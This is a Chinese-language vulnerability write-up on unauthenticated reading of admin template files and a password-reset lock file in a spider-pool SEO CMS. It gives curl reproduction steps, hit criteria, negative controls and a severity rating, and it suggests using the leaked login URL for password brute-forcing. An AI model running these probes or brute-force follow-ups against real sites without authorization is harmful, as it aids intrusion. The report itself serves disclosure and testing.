# xxfseo 站群 CMS（蜘蛛池/泛目录）后台模板源码未授权可读

## 前置条件
- 目标为 xxfseo 系「蜘蛛池/泛目录」站群 CMS（PHP）。
- 后台模板放在 `/static/admin/`，模板语法特征：`{include file="header.html"}`、`{if $admin_safecode}`、`{url('admin/login/check')}`。
- 可直连源站：`curl -sk --noproxy '*' --http1.1`；`Host`/SNI 用该站品牌域名（错域会落到默认站）。
- 无需任何账号 / Cookie / Token。

## 复现

```bash
for f in login header config article cache; do
  curl -sk --noproxy '*' --http1.1 -H 'Host: <BRAND_HOST>' \
       -o "tpl_$f.html" -w "$f %{http_code} %{size_download}\n" \
       "https://<TARGET_IP>/static/admin/$f.html"
done

curl -sk --noproxy '*' --http1.1 -H 'Host: <BRAND_HOST>' \
     "https://<TARGET_IP>/temp/repass.lock" -D -
```

## 判据

1. `/static/admin/login.html` → `200`（实测 3321B），正文是**未渲染模板源码**：
```html
{include file="header.html"}
<form method="post">
  <input name="username">
  <input name="password">
  {if $admin_safecode}安全码{/if}
  {if $admin_login_vcode}验证码 …?admin-login-vcode{/if}
  url:"{url('admin/login/check')}"
</form>
```
2. `/static/admin/config.html` → `200`（实测 19628B），含：
   - `name="con[admin_safecode]"`
   - `name="con[admin_login_vcode]"`
   - `name="con[admin_dmlimit_list]"`
   - `name="con[admin_iplimit]"`
   - `"?admin-config-get_redis"`
3. 其他真实文件：`article.html` 7854B、`cache.html` 5266B、`header.html` 269B、`admin.css` 17617B。
4. `/temp/repass.lock` → `200`、`Content-Length: 10`，正文为 10 位 Unix 时间戳（如 `1764564838`），即密码重置锁的内容。
5. **阴性对照（必须做）**：
   - `/static/admin/main.html`、`/static/admin/welcome.html`、`/template/default/index.html` 等**不存在**文件 → `200` 但约 78–83KB 的「HTML SiteMap」随机链接页（catch-all 兜底）；
   - `/static/` 目录本身 → 常 `403/146B`；
   - `/static/images/logo.png` → 200 且是真 PNG。
   只有「几百字节/几 KB + 含 `{include file=}` 等模板语法」才是真模板文件，**不要把 200 的 SiteMap 当命中**。

## 泄露内容与利用
- 后台登录表单字段与动作 URL：`admin/login/check`，可直接用于口令爆破或验证码逻辑分析；
- 后台安全机制开关：`admin_safecode`（安全码）、`admin_login_vcode`（登录验证码）、`admin_dmlimit_list`（上传大小限制）、`admin_iplimit`（IP 限制）；
- `repass.lock` 时间戳：推断密码重置锁是否仍在有效期、重置动作发生的时间窗口。

## 失败常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 403 | `/static/` 目录已被 deny |
| 200/80KB HTML SiteMap | catch-all 回落，非模板文件，换文件名或放弃 |
| 0B / 超时 | 应用层 tarpit 兜底 |
| 拿到代理页 | 未加 `--noproxy '*'` |
| Host 不对返回默认站 | 必须用该站品牌域做 Host/SNI |

## 影响与定级
后台表单字段、动作 URL、安全码/验证码/IP 限制等机制全部暴露，属机制级信息泄露（medium）；不直接提供登录态。